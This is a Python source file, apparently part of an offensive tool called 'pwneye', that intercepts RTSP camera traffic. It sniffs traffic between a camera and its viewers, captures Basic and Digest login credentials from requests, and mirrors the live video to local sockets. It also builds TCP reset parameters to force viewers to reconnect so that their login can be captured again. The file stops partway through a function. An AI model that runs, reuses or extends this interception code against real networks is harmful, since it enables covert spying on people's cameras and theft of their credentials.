from __future__ import annotations

import base64
import ipaddress
import os
import queue
import re
import socket
import tempfile
import threading
import time

from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import urlparse

from scapy.all import AsyncSniffer, IP, Raw, TCP, UDP

from pwneye.core.network.rtsp import _parse_www_authenticate


_REQUEST_LINE = re.compile(r"^([A-Z_]+)\s+(\S+)\s+RTSP/\d+\.\d+$")
_RESPONSE_LINE = re.compile(r"^RTSP/\d+\.\d+\s+(\d{3})\s*(.*)$")

MIRROR_PREBUFFER_MAX_BYTES = 8 * 1024 * 1024
MIRROR_PREBUFFER_MAX_PACKETS = 4096

_RTSP_METHODS = (
    "OPTIONS",
    "DESCRIBE",
    "ANNOUNCE",
    "SETUP",
    "PLAY",
    "PAUSE",
    "TEARDOWN",
    "GET_PARAMETER",
    "SET_PARAMETER",
    "REDIRECT",
    "RECORD",
)


class RtspMitmError(RuntimeError):
    """Raised when RTSP traffic interception cannot be started."""


@dataclass
class TransportInfo:
    kind: str
    client_port: int | None = None
    server_port: int | None = None
    interleaved: int | None = None
    interleaved_rtcp: int | None = None
    ssrc: str | None = None
    raw: str = ""


@dataclass
class MediaTrack:
    index: int
    media: str
    port: int
    proto: str
    payload_types: list[int] = field(default_factory=list)
    control: str | None = None
    codec: str = ""
    transport: TransportInfo | None = None
    local_port: int | None = None
    media_seen: bool = False


@dataclass
class MirrorSink:
    path: str
    ports: list[int]
    sender: socket.socket


@dataclass
class RtspSession:
    key: tuple[str, str, int]
    client_ip: str
    camera_ip: str
    client_port: int
    camera_port: int = 554
    url: str | None = None
    sdp: str | None = None
    tracks: list[MediaTrack] = field(default_factory=list)
    cseq_requests: dict[Any, tuple[str, str]] = field(default_factory=dict)
    pending_setup: dict[Any, str] = field(default_factory=dict)
    pending_transports: list[tuple[str, str]] = field(default_factory=list)
    active: bool = False
    ready_emitted: bool = False
    mirror_active: bool = False
    mirror_track_index: int | None = None
    prebuffer: list[tuple[int, bytes]] = field(default_factory=list)
    prebuffer_bytes: int = 0
    sdp_path: str | None = None
    sinks: list[MirrorSink] = field(default_factory=list)
    session_announced: bool = False
    media_without_sdp_warned: bool = False
    updated_at: float = 0.0

    def close_mirror(self) -> None:
        for sink in self.sinks:
            try:
                sink.sender.close()
            except OSError:
                pass
            try:
                Path(sink.path).unlink(missing_ok=True)
            except OSError:
                pass
        self.sinks.clear()
        self.prebuffer.clear()
        self.prebuffer_bytes = 0
        self.mirror_active = False
        self.mirror_track_index = None
        self.sdp_path = None


@dataclass
class _TcpFlow:
    next_seq: int | None = None
    latest_seq: int | None = None
    segments: dict[int, bytes] = field(default_factory=dict)
    buffer: bytearray = field(default_factory=bytearray)
    interleaved_mode: bool = False
    interleaved_channels: set[int] = field(default_factory=set)
    rtsp_seen: bool = False

    def observe(self, seq: int, payload: bytes, flags: int = 0) -> None:
        """
        Track a TCP segment including pure ACKs/SYN/FIN so RST injection can
        use a sequence number inside the peer receive window.
        """
        syn = bool(flags & 0x02)
        fin = bool(flags & 0x01)
        if syn:
            data_seq = seq + 1
            if self.next_seq is None:
                self.next_seq = seq
            if self.next_seq == seq:
                self.next_seq = seq + 1
        else:
            data_seq = seq
            if self.next_seq is None:
                self.next_seq = seq

        if payload:
            self.feed(data_seq, payload)

        end = data_seq + len(payload) + (1 if fin else 0)
        if self.latest_seq is None or end > self.latest_seq:
            self.latest_seq = end

    def feed(self, seq: int, data: bytes) -> None:
        if not data:
            return
        if self.next_seq is None:
            self.next_seq = seq

        end = seq + len(data)
        if self.latest_seq is None or end > self.latest_seq:
            self.latest_seq = end
        if end <= self.next_seq:
            return

        if seq < self.next_seq:
            data = data[self.next_seq - seq:]
            seq = self.next_seq

        if seq == self.next_seq:
            self._append_contiguous(data)
            return

        existing = self.segments.get(seq)
        if existing is None or len(data) > len(existing):
            self.segments[seq] = data

        if len(self.segments) >= 2:
            # A single missing TCP segment can otherwise stall a live
            # interleaved RTP/RTSP flow forever. Skip forward to the next
            # available segment; the RTSP parser will resynchronize on the
            # next interleaved frame boundary.
            self._skip_gap()

    def _append_contiguous(self, chunk: bytes) -> None:
        self.buffer.extend(chunk)
        self.next_seq = (self.next_seq or 0) + len(chunk)
        if self.latest_seq is None or self.next_seq > self.latest_seq:
            self.latest_seq = self.next_seq
        while self.next_seq in self.segments:
            following = self.segments.pop(self.next_seq)
            self.buffer.extend(following)
            self.next_seq += len(following)

    def _skip_gap(self) -> None:
        while self.segments:
            earliest = min(self.segments)
            if earliest > (self.next_seq or 0):
                self.next_seq = earliest
            chunk = self.segments.pop(earliest)
            self._append_contiguous(chunk)
        if len(self.segments) > 64:
            # Keep memory bounded on pathological traffic.
            for key in sorted(self.segments)[:-32]:
                self.segments.pop(key, None)


def parse_transport_header(value: str) -> TransportInfo | None:
    """
    Parse an RTSP Transport header into a normalized description.
    """
    if not value:
        return None

    candidate = value.split(",")[0].strip()
    if not candidate:
        return None

    tokens = [token.strip() for token in candidate.split(";")]
    proto = tokens[0].upper() if tokens else ""
    params: dict[str, str] = {}

    for token in tokens[1:]:
        if not token:
            continue
        if "=" in token:
            key, val = token.split("=", 1)
            params[key.strip().lower()] = val.strip().strip('"')
        else:
            params[token.strip().lower()] = ""

    def parse_port(name: str) -> int | None:
        raw = params.get(name)
        if not raw:
            return None
        match = re.match(r"(\d+)", raw)
        if match is None:
            return None
        try:
            return int(match.group(1))
        except ValueError:
            return None

    interleaved = None
    interleaved_rtcp = None
    if "interleaved" in params:
        match = re.match(r"(\d+)(?:-(\d+))?", params["interleaved"])
        if match:
            interleaved = int(match.group(1))
            if match.group(2):
                interleaved_rtcp = int(match.group(2))

    is_tcp = "TCP" in proto or interleaved is not None
    kind = "tcp" if is_tcp else "udp"

    return TransportInfo(
        kind=kind,
        client_port=parse_port("client_port"),
        server_port=parse_port("server_port"),
        interleaved=interleaved,
        interleaved_rtcp=interleaved_rtcp,
        ssrc=params.get("ssrc"),
        raw=candidate,
    )


def _normalize_url(raw_url: str, camera_ip: str, camera_port: int) -> str:
    if raw_url.startswith("rtsp://"):
        parsed = urlparse(raw_url)
        path = parsed.path or "/"
        if parsed.query:
            path = f"{path}?{parsed.query}"
        host = parsed.hostname or camera_ip
        port = parsed.port or camera_port
        return f"rtsp://{host}:{port}{path}"

    path = raw_url if raw_url.startswith("/") else f"/{raw_url}"
    return f"rtsp://{camera_ip}:{camera_port}{path}"


def _header_int(headers: dict[str, str], name: str, default: int = 0) -> int:
    raw = headers.get(name, "")
    try:
        return int(str(raw).strip())
    except (TypeError, ValueError):
        return default


def _parse_sdp_tracks(sdp: str) -> list[MediaTrack]:
    tracks: list[MediaTrack] = []
    current: MediaTrack | None = None

    for raw_line in sdp.splitlines():
        line = raw_line.strip()
        if not line:
            continue

        if line.startswith("m="):
            parts = line[2:].split()
            if len(parts) < 3:
                current = None
                continue
            media = parts[0]
            try:
                port = int(parts[1])
            except ValueError:
                port = 0
            proto = parts[2]
            payload_types: list[int] = []
            for value in parts[3:]:
                try:
                    payload_types.append(int(value))
                except ValueError:
                    continue
            current = MediaTrack(
                index=len(tracks),
                media=media,
                port=port,
                proto=proto,
                payload_types=payload_types,
            )
            tracks.append(current)
            continue

        if current is not None and line.startswith("a=control:"):
            current.control = line[len("a=control:"):].strip()
            continue

        if current is not None and line.startswith("a=rtpmap:") and not current.codec:
            value = line[len("a=rtpmap:"):].strip()
            parts = value.split(None, 1)
            if len(parts) == 2:
                encoding = parts[1].split("/", 1)[0].strip().lower()
                if encoding:
                    current.codec = encoding

    return tracks


def build_local_sdp(
    sdp: str,
    local_ports: list[int],
    include_indices: set[int] | None = None,
) -> str:
    """
    Build a localhost SDP that exposes the intercepted RTP tracks on local UDP ports.
    When include_indices is provided, media sections outside that set are omitted.
    """
    lines = [line.strip() for line in sdp.replace("\r\n", "\n").split("\n") if line.strip()]
    has_session_c = any(line.startswith("c=") for line in lines[: _first_media_index(lines)])
    output: list[str] = []
    media_index = -1
    inserted_session_c = False
    skipping = False

    for line in lines:
        if line.startswith("m="):
            media_index += 1
            skipping = include_indices is not None and media_index not in include_indices
            if skipping:
                continue
            parts = line[2:].split()
            if len(parts) >= 2 and 0 <= media_index < len(local_ports):
                parts[1] = str(local_ports[media_index])
            output.append("m=" + " ".join(parts))
            continue

        if skipping:
            continue

        if line.startswith("c="):
            output.append("c=IN IP4 127.0.0.1")
            continue

        if line.startswith("a=control:"):
            # Local SDP files are consumed directly by ffmpeg; control URLs
            # are only meaningful for RTSP sessions.
            continue

        output.append(line)

        if (
            media_index < 0
            and line.startswith("t=")
            and not has_session_c
            and not inserted_session_c
        ):
            output.append("c=IN IP4 127.0.0.1")
            inserted_session_c = True

    if not has_session_c and not inserted_session_c:
        output.insert(0, "c=IN IP4 127.0.0.1")

    return "\r\n".join(output) + "\r\n"


def _first_media_index(lines: list[str]) -> int:
    for index, line in enumerate(lines):
        if line.startswith("m="):
            return index
    return len(lines)


class RtspInterceptor:
    """
    Sniff RTSP/RTP traffic for a camera, capture authentication material and
    mirror active media sessions to local UDP sockets.
    """

    def __init__(
        self,
        *,
        interface_names: Iterable[str],
        camera_ip: str,
        viewer_ip: str | None,
        local_subnet: ipaddress.IPv4Network | str | None = None,
        ignored_ips: Iterable[str] = (),
        events: queue.Queue | None = None,
    ) -> None:
        self.interface_names = list(interface_names)
        self.camera_ip = camera_ip
        self.viewer_ip = viewer_ip  # None means all hosts on the subnet
        self.local_subnet = (
            ipaddress.IPv4Network(local_subnet) if local_subnet is not None else None
        )
        self.ignored_ips = {str(ip) for ip in ignored_ips if ip}
        self.events: queue.Queue = events if events is not None else queue.Queue()

        self._lock = threading.RLock()
        self._stop_event = threading.Event()
        self._sniffers: list[AsyncSniffer] = []
        self._flows: dict[tuple[str, int, str, int], _TcpFlow] = {}
        self._sessions: dict[tuple[str, str, int], RtspSession] = {}

        self._basic_seen: set[tuple[str, str, str]] = set()
        self._digest_seen: set[tuple[str, str, str, str, str, str]] = set()
        self._midstream_warned: set[tuple[str, str, str]] = set()
        self._fresh_connections: dict[tuple[str, str], float] = {}
        self._connect_event_seen: dict[tuple[str, int], float] = {}
        self._started = False

    # ------------------------------------------------------------------
    # Lifecycle
    # ------------------------------------------------------------------

    def start(self) -> None:
        if self._started:
            return
        self._stop_event.clear()

        for interface_name in self.interface_names:
            if self.viewer_ip:
                bpf_filter = f"host {self.camera_ip} and host {self.viewer_ip}"
            elif self.local_subnet is not None:
                bpf_filter = f"host {self.camera_ip} and net {self.local_subnet}"
            else:
                bpf_filter = f"host {self.camera_ip}"
            try:
                sniffer = AsyncSniffer(
                    iface=interface_name,
                    filter=bpf_filter,
                    prn=self._on_packet,
                    store=False,
                )
                sniffer.start()
            except Exception as exc:
                self.stop()
                raise RtspMitmError(
                    f"Unable to capture RTSP traffic on interface {interface_name}: {exc}"
                ) from exc
            self._sniffers.append(sniffer)

        self._started = True

    def stop(self) -> None:
        self._stop_event.set()
        for sniffer in self._sniffers:
            try:
                sniffer.stop()
            except Exception:
                pass
        self._sniffers.clear()
        self._started = False

    def shutdown(self) -> None:
        self.stop()
        self._stop_event.set()
        with self._lock:
            for session in self._sessions.values():
                try:
                    session.close_mirror()
                except Exception:
                    pass

    def close_session_mirror(self, session: RtspSession) -> None:
        with self._lock:
            session.close_mirror()

    # ------------------------------------------------------------------
    # Event helpers
    # ------------------------------------------------------------------

    def _emit(self, event: dict[str, Any]) -> None:
        self.events.put(event)

    # ------------------------------------------------------------------
    # Packet capture
    # ------------------------------------------------------------------

    def _allow_peer(self, peer_ip: str) -> bool:
        """
        Ignore traffic between the camera and hosts that cannot be the local
        viewer (e.g. the camera's cloud/P2P connections to internet servers).
        """
        if not peer_ip or peer_ip == self.camera_ip:
            return False
        if self.viewer_ip is not None:
            return peer_ip == self.viewer_ip
        if peer_ip in self.ignored_ips:
            return False
        if self.local_subnet is not None:
            try:
                return ipaddress.IPv4Address(peer_ip) in self.local_subnet
            except ValueError:
                return False
        return True

    def _on_packet(self, packet) -> None:
        try:
            ip_layer = packet.getlayer(IP)
            if ip_layer is None:
                return
            src_ip = str(ip_layer.src)
            dst_ip = str(ip_layer.dst)

            if src_ip == self.camera_ip:
                peer_ip = dst_ip
            elif dst_ip == self.camera_ip:
                peer_ip = src_ip
            else:
                return
            if not self._allow_peer(peer_ip):
                return

            tcp_layer = packet.getlayer(TCP)
            if tcp_layer is not None:
                raw_layer = packet.getlayer(Raw)
                payload = bytes(raw_layer.load) if raw_layer is not None else b""
                flags = int(tcp_layer.flags)
                if (
                    src_ip != self.camera_ip
                    and dst_ip == self.camera_ip
                    and flags & 0x02
                    and not flags & 0x10
                ):
                    now = time.monotonic()
                    self._fresh_connections[(src_ip, self.camera_ip)] = now
                    dst_port = int(tcp_layer.dport)
                    if dst_port in (554, 8554, 10554):
                        last_emit = self._connect_event_seen.get((src_ip, dst_port), 0.0)
                        if now - last_emit >= 0.5:
                            self._connect_event_seen[(src_ip, dst_port)] = now
                            self._emit({
                                "type": "connect",
                                "client_ip": src_ip,
                                "camera_ip": self.camera_ip,
                                "port": dst_port,
                            })
                key = (src_ip, int(tcp_layer.sport), dst_ip, int(tcp_layer.dport))
                flow = self._flows.get(key)
                if flow is None:
                    flow = _TcpFlow()
                    self._flows[key] = flow
                flow.observe(
                    int(tcp_layer.seq),
                    payload,
                    flags,
                )
                if payload:
                    self._drain_tcp_flow(key, flow)
                return

            udp_layer = packet.getlayer(UDP)
            if udp_layer is not None and src_ip == self.camera_ip:
                raw_layer = packet.getlayer(Raw)
                if raw_layer is None:
                    return
                self._handle_udp_rtp(
                    src_ip,
                    int(udp_layer.sport),
                    dst_ip,
                    int(udp_layer.dport),
                    bytes(raw_layer.load),
                )
        except Exception:
            # Capture callbacks must never kill the sniffer thread.
            pass

    def _drain_tcp_flow(self, key: tuple[str, int, str, int], flow: _TcpFlow) -> None:
        buffer = flow.buffer
        camera_direction = key[0] == self.camera_ip
        while buffer:
            if camera_direction and buffer[0] == 0x24:  # '$' interleaved RTP/RTCP frame
                if len(buffer) < 4:
                    return
                channel = buffer[1]
                length = int.from_bytes(buffer[2:4], "big")
                if channel > 31 or length < 8 or length > 65535:
                    flow.interleaved_mode = True
                    del buffer[:1]
                    self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None)
                    continue
                if len(buffer) < 4 + length:
                    return
                payload = bytes(buffer[4:4 + length])
                del buffer[:4 + length]
                flow.interleaved_mode = True
                flow.interleaved_channels.add(channel)
                flow.rtsp_seen = True
                self._handle_interleaved(key, channel, payload)
                continue

            if flow.interleaved_mode:
                if self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None):
                    continue
                if key[0] == self.camera_ip:
                    self._warn_midstream(key[2], self.camera_ip, "tcp")
                return

            if (
                key[0] == self.camera_ip
                and len(buffer) >= 5
                and not all(32 <= byte < 127 for byte in buffer[:4])
                and not buffer.startswith(b"RTSP/")
                and not _REQUEST_LINE.match(
                    bytes(buffer[:64]).split(b"\r\n", 1)[0].decode("latin-1", errors="ignore")
                )
            ):
                # The capture may start in the middle of an already active
                # interleaved RTP-over-TCP stream. Detect the first valid '$'
                # frame boundary instead of waiting forever for RTSP headers.
                if self._resync_interleaved_buffer(buffer, None):
                    flow.interleaved_mode = True
                    self._warn_midstream(key[2], self.camera_ip, "tcp")
                    continue

            header_end = buffer.find(b"\r\n\r\n")
            if header_end < 0:
                if len(buffer) > 131072:
                    del buffer[:]
                return

            header_bytes = bytes(buffer[:header_end])
            lines = header_bytes.decode("utf-8", errors="ignore").split("\r\n")
            first_line = lines[0] if lines else ""
            if not (first_line.startswith("RTSP/") or _REQUEST_LINE.match(first_line)):
                self._resync_flow_buffer(buffer)
                continue
            flow.rtsp_seen = True

            headers: dict[str, str] = {}
            for line in lines[1:]:
                if ":" not in line:
                    continue
                header_name, header_value = line.split(":", 1)
                headers[header_name.strip().lower()] = header_value.strip()

            content_length = _header_int(headers, "content-length", 0)
            if content_length < 0 or content_length > 2 * 1024 * 1024:
                del buffer[:header_end + 4]
                continue
            total_length = header_end + 4 + content_length
            if len(buffer) < total_length:
                return

            body = bytes(buffer[header_end + 4:total_length]).decode(
                "utf-8", errors="ignore"
            )
            del buffer[:total_length]
            self._handle_rtsp_text(key, first_line, headers, body)

    @staticmethod
    def _resync_flow_buffer(buffer: bytearray) -> None:
        data = bytes(buffer)
        candidates = [data.find(b"\r\nRTSP/")]
        for method in _RTSP_METHODS:
            position = data.find(f"\r\n{method} ".encode("ascii"))
            if position >= 0:
                candidates.append(position)
        valid = [position for position in candidates if position >= 0]
        if valid:
            start = min(valid) + 2
            del buffer[:start]
            return
        header_end = data.find(b"\r\n\r\n")
        if header_end >= 0:
            del buffer[:header_end + 4]
        else:
            del buffer[:]

    @staticmethod
    def _resync_interleaved_buffer(
        buffer: bytearray,
        allowed_channels: set[int] | None = None,
    ) -> bool:
        """
        Find the next plausible '$' interleaved RTP/RTCP frame boundary.
        Returns True when the buffer was moved to a candidate frame.
        """
        data = bytes(buffer)
        limit = len(data) - 4
        for index in range(0, max(0, limit)):
            if data[index] != 0x24:
                continue
            channel = data[index + 1]
            length = int.from_bytes(data[index + 2:index + 4], "big")
            if allowed_channels is not None and channel not in allowed_channels:
                continue
            if channel > 31 or length < 12 or length > 65535:
                continue
            if (data[index + 4] >> 6) != 2:
                continue
            del buffer[:index]
            return True

        # Keep a trailing partial frame header if present, otherwise drop the
        # unparseable garbage so the live stream can recover.
        if len(data) >= 4:
            tail = data[-4:]
            for offset in range(len(tail)):
                if tail[offset] == 0x24:
                    del buffer[:len(data) - len(tail) + offset]
                    return False
        del buffer[:]
        return False

    # ------------------------------------------------------------------
    # RTSP message handling
    # ------------------------------------------------------------------

    def _handle_rtsp_text(
        self,
        key: tuple[str, int, str, int],
        first_line: str,
        headers: dict[str, str],
        body: str,
    ) -> None:
        src_ip, src_port, dst_ip, dst_port = key
        response_match = _RESPONSE_LINE.match(first_line)
        request_match = _REQUEST_LINE.match(first_line)

        if request_match:
            if dst_ip != self.camera_ip:
                return
            self._handle_request(
                client_ip=src_ip,
                client_port=src_port,
                camera_ip=dst_ip,
                camera_port=dst_port,
                method=request_match.group(1),
                raw_url=request_match.group(2),
                headers=headers,
            )
            return

        if response_match:
            if src_ip != self.camera_ip:
                return
            self._handle_response(
                camera_ip=src_ip,
                camera_port=src_port,
                client_ip=dst_ip,
                client_port=dst_port,
                status_code=int(response_match.group(1)),
                headers=headers,
                body=body,
            )

    def _get_session(
        self,
        client_ip: str,
        camera_ip: str,
        client_port: int,
        camera_port: int,
    ) -> RtspSession:
        key = (client_ip, camera_ip, client_port)
        session = self._sessions.get(key)
        if session is None:
            session = RtspSession(
                key=key,
                client_ip=client_ip,
                camera_ip=camera_ip,
                client_port=client_port,
                camera_port=camera_port,
            )
            self._sessions[key] = session
        return session

    def _handle_request(
        self,
        *,
        client_ip: str,
        client_port: int,
        camera_ip: str,
        camera_port: int,
        method: str,
        raw_url: str,
        headers: dict[str, str],
    ) -> None:
        url = _normalize_url(raw_url, camera_ip, camera_port)
        with self._lock:
            session = self._get_session(client_ip, camera_ip, client_port, camera_port)
            session.updated_at = time.monotonic()
            session.camera_port = camera_port
            if method == "DESCRIBE" and (
                session.sdp is not None
                or session.tracks
                or session.sdp_path is not None
                or session.ready_emitted
            ):
                # A viewer may reuse the same TCP tuple for a new session.
                # Reset the media state so the new handshake produces a fresh
                # stream event instead of reusing stale transports/prebuffer.
                session.close_mirror()
                session.sdp = None
                session.tracks = []
                session.pending_setup.clear()
                session.pending_transports.clear()
                session.active = False
                session.ready_emitted = False
                session.mirror_active = False
                session.media_without_sdp_warned = False
            if session.url is None or method == "DESCRIBE":
                session.url = url

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            session.cseq_requests[cseq] = (method, url)

            if method == "SETUP":
                session.pending_setup[cseq] = url
            elif method == "PLAY":
                session.active = True
            elif method == "TEARDOWN":
                session.active = False

            if not session.session_announced:
                session.session_announced = True
                self._emit({
                    "type": "session",
                    "client_ip": client_ip,
                    "camera_ip": camera_ip,
                    "url": url,
                })

        authorization = headers.get("authorization")
        if authorization:
            with self._lock:
                session = self._sessions.get((client_ip, camera_ip, client_port))
                stream_url = session.url if session is not None and session.url else url
            self._handle_authorization(
                authorization=authorization,
                method=method,
                url=url,
                stream_url=stream_url,
                headers=headers,
                client_ip=client_ip,
            )

    def _handle_response(
        self,
        *,
        camera_ip: str,
        camera_port: int,
        client_ip: str,
        client_port: int,
        status_code: int,
        headers: dict[str, str],
        body: str,
    ) -> None:
        with self._lock:
            session = self._sessions.get((client_ip, camera_ip, client_port))
            if session is None:
                session = self._get_session(
                    client_ip, camera_ip, client_port, camera_port
                )

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            request_info = session.cseq_requests.get(cseq)
            method = request_info[0] if request_info else ""
            request_url = request_info[1] if request_info else (session.url or "")

            if status_code == 200 and body.strip().startswith("v=0"):
                session.sdp = body
                session.tracks = _parse_sdp_tracks(body)
                if session.pending_transports:
                    pending = list(session.pending_transports)
                    session.pending_transports.clear()
                    for setup_url, transport_raw in pending:
                        self._assign_transport(session, setup_url, transport_raw)
                return

            if method == "SETUP" and status_code == 200:
                transport_header = headers.get("transport")
                if transport_header:
                    setup_url = session.pending_setup.pop(cseq, request_url)
                    if session.sdp is not None:
                        self._assign_transport(session, setup_url, transport_header)
                    else:
                        session.pending_transports.append((setup_url, transport_header))
                return

            if method == "PLAY" and status_code == 200:
                session.active = True
            elif method == "TEARDOWN" and status_code == 200:
                session.active = False

    def _assign_transport(
        self,
        session: RtspSession,
        setup_url: str,
        transport_header: str,
    ) -> MediaTrack | None:
        transport = parse_transport_header(transport_header)
        if transport is None:
            return None

        track = None
        setup_path = urlparse(setup_url).path or ""
        for candidate in session.tracks:
            if candidate.transport is not None:
                continue
            control = (candidate.control or "").strip()
            if control and control != "*":
                control_path = urlparse(control).path if control.startswith("rtsp://") else control
                if control_path and (
                    setup_path.endswith(control_path)
                    or setup_path.rstrip("/").endswith(control_path.rstrip("/"))
                ):
                    track = candidate
                    break

        if track is None:
            for candidate in session.tracks:
                if candidate.transport is None:
                    track = candidate
                    break

        if track is None and session.tracks:
            track = session.tracks[-1]

        if track is not None:
            track.transport = transport
        return track

    def _handle_interleaved(
        self,
        key: tuple[str, int, str, int],
        channel: int,
        payload: bytes,
    ) -> None:
        src_ip, _, dst_ip, client_port = key
        if src_ip != self.camera_ip:
            return
        if len(payload) < 12 or (payload[0] >> 6) != 2:
            return
        with self._lock:
            session = self._sessions.get((dst_ip, src_ip, client_port))
            if session is None:
                self._warn_midstream(dst_ip, src_ip, "tcp")
                return
            for track in session.tracks:
                transport = track.transport
                if transport is None or transport.kind != "tcp":
                    continue
                if transport.interleaved != channel:
                    continue
                self._deliver_track_media(session, track, payload)
                return

    def _handle_udp_rtp(
        self,
        src_ip: str,
        src_port: int,
        dst_ip: str,
        dst_port: int,
        payload: bytes,
    ) -> None:
        if len(payload) < 12 or (payload[0] >> 6) != 2:
            return
        try:
            destination = ipaddress.IPv4Address(dst_ip)
        except ValueError:
            return
        if self.viewer_ip and dst_ip != self.viewer_ip:
            return
        if self.local_subnet is not None and destination not in self.local_subnet:
            return
        payload_type = payload[1] & 0x7F

        with self._lock:
            sessions = [
                session
                for session in self._sessions.values()
                if session.camera_ip == src_ip and session.client_ip == dst_ip
            ]
            if not sessions:
                self._warn_midstream(dst_ip, src_ip, "udp")
                return

            for session in sessions:
                if session.sdp is None:
                    if not session.media_without_sdp_warned:
                        session.media_without_sdp_warned = True
                        self._emit({
                            "type": "warning",
                            "message": (
                                "Observed RTSP media between {client} and {camera}, "
                                "but the session SDP was not captured; waiting for a new RTSP handshake"
                            ).format(client=dst_ip, camera=src_ip),
                        })
                    continue

                matched_track = None
                for track in session.tracks:
                    transport = track.transport
                    if transport is None or transport.kind != "udp":
                        continue
                    port_match = (
                        (transport.server_port is not None and transport.server_port == src_port)
                        or (transport.client_port is not None and transport.client_port == dst_port)
                    )
                    type_match = payload_type in track.payload_types
                    if port_match or (type_match and len(session.tracks) == 1):
                        matched_track = track
                        break

                if matched_track is None and len(session.tracks) == 1:
                    if payload_type in session.tracks[0].payload_types or not session.tracks[0].payload_types:
                        matched_track = session.tracks[0]

                if matched_track is not None:
                    self._deliver_track_media(session, matched_track, payload)
                    return

    def _send_to_sink(
        self,
        sink: MirrorSink,
        track_index: int,
        payload: bytes,
    ) -> None:
        if track_index >= len(sink.ports):
            return
        target_port = sink.ports[track_index]
        if target_port <= 0:
            return
        try:
            sink.sender.sendto(payload, ("127.0.0.1", target_port))
        except OSError:
            # The local relay may not be listening yet or the socket may
            # have received an ICMP error; recreate this sender lazily.
            try:
                sink.sender.close()
            except OSError:
                pass
            try:
                sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sender.bind(("127.0.0.1", 0))
                sink.sender = sender
            except OSError:
                pass

    def _mirror_send_all(
        self,
        session: RtspSession,
        track_index: int,
        payload: bytes,
    ) -> None:
        for sink in list(session.sinks):
            self._send_to_sink(sink, track_index, payload)

    def _mirror_send_all(
        self,
        session: RtspSession,
        track_index: int,
        payload: bytes,
    ) -> None:
        for sink in list(session.sinks):
            self._send_to_sink(sink, track_index, payload)

    def _deliver_track_media(
        self,
        session: RtspSession,
        track: MediaTrack,
        payload: bytes,
    ) -> None:
        if (
            track.media != "video"
            and any(candidate.media == "video" for candidate in session.tracks)
        ):
            return
        if not self._ensure_mirror(session, track):
            return
        if track.local_port is None:
            return

        if session.mirror_active:
            self._mirror_send_all(session, track.index, payload)
        else:
            # Extra sinks (snapshot/recording) are live immediately; the
            # primary viewer sink is activated separately.
            for sink in list(session.sinks[1:]):
                self._send_to_sink(sink, track.index, payload)
            if (
                session.prebuffer_bytes < MIRROR_PREBUFFER_MAX_BYTES
                and len(session.prebuffer) < MIRROR_PREBUFFER_MAX_PACKETS
            ):
                session.prebuffer.append((track.index, payload))
                session.prebuffer_bytes += len(payload)

        if not track.media_seen:
            track.media_seen = True

        if not session.ready_emitted:
            session.ready_emitted = True
            self._emit({
                "type": "stream",
                "camera_ip": session.camera_ip,
                "camera_port": session.camera_port,
                "viewer_ip": session.client_ip,
                "url": session.url or f"rtsp://{session.camera_ip}:{session.camera_port}/",
                "sdp_path": session.sdp_path,
                "session_key": session.key,
                "transport": track.transport.raw if track.transport else "unknown",
                "codec": self._describe_track(session, track),
            })

    def activate_mirror(self, session_key: tuple[str, str, int]) -> bool:
        """
        Flush the buffered initial RTP burst to the primary viewer sink and
        enable immediate low-latency live forwarding.
        """
        key = tuple(session_key)
        with self._lock:
            session = self._sessions.get(key)
            if session is None:
                return False
            if session.mirror_active:
                return True
            if not session.sinks:
                return False

            primary = session.sinks[0]
            buffered = list(session.prebuffer)
            # Send in small fast batches: fast enough to avoid accumulating
            # playback lag, while yielding briefly so ffmpeg's UDP receive
            # buffer does not drop the opening keyframe on large bursts.
            for offset in range(0, len(buffered), 32):
                for track_index, payload in buffered[offset:offset + 32]:
                    self._send_to_sink(primary, track_index, payload)
                if offset + 32 < len(buffered):
                    time.sleep(0.001)
            session.prebuffer.clear()
            session.prebuffer_bytes = 0
            session.mirror_active = True
            return True

    def handshake_in_progress(self, viewer_ip: str) -> bool:
        """
        Return True when a fresh RTSP handshake/connection from this viewer is
        already in progress and must not be reset by stale reconnect retries.
        """
        now = time.monotonic()
        with self._lock:
            if any(
                session.client_ip == viewer_ip
                and session.camera_ip == self.camera_ip
                and session.updated_at > 0.0
                and now - session.updated_at < 3.0
                for session in self._sessions.values()
            ):
                return True
            return any(
                client_ip == viewer_ip
                and self.camera_ip == camera_ip
                and now - seen_at < 3.0
                for (client_ip, camera_ip), seen_at in self._fresh_connections.items()
            )

    def force_disconnect(self, viewer_ip: str) -> list[dict[str, Any]]:
        """
        Build TCP RST parameters for all tracked connections between a viewer
        and the camera, then drop their flow/session state so the reconnect
        handshake is parsed cleanly.
        """
        resets: list[dict[str, Any]] = []
        with self._lock:
            if self.handshake_in_progress(viewer_ip):
                return []
            for key, flow in list(self._flows.items()):
                src_ip, src_port, dst_ip, dst_port = key
                if self.camera_ip not in (src_ip, dst_ip):
                    continue
                if viewer_ip not in (src_ip, dst_ip) or src_ip == dst_ip:
                    continue
                camera_port = src_port if src_ip == self.camera_ip else dst_port
                reverse = self._flows.get((dst_ip, dst_port, src_ip, src_port))
                if (
                    camera_port != 554
                    and not flow.rtsp_seen
                    and not (reverse is not None and reverse.rtsp_seen)
                ):
                    continue
                seq = flow.latest_seq
                if seq is None:
                    seq = flow.next_seq
                if seq is None and flow.segments:
                    seq = min(flow.segments)
                if seq is None:
                    continue
                resets.append({
                    "src_ip": src_ip,
                    "dst_ip": dst_ip,
                    "src_port": src_port,
                    "dst_port": dst_port,
                    "seq": int(seq),
                })

            for key in list(self._flows):
                src_ip, _, dst_ip, _ = key
                if self.camera_ip in (src_ip, dst_ip) and viewer_ip in (src_ip, dst_ip):
                    self._flows.pop(key, None)

            for session_key in list(self._sessions):
                client_ip, camera_ip, _ = session_key
                if client_ip == viewer_ip and camera_ip == self.camera_ip:
                    session = self._sessions.pop(session_key)
                    try:
                        session.close_mirror()
                    except Exception:
                        pass

            self._midstream_warned = {
                item
                for item in self._midstream_warned
                if not (
                    item[0] == viewer_ip
                    and item[1] == self.camera_ip
                )
            }
        return resets

    @staticmethod
    def _describe_track(session: RtspSession, track: MediaTrack) -> str:
        if track.payload_types:
            prefix = f"a=rtpmap:{track.payload_types[0]} "
            for line in (session.sdp or "").splitlines():
                if line.startswith(prefix):
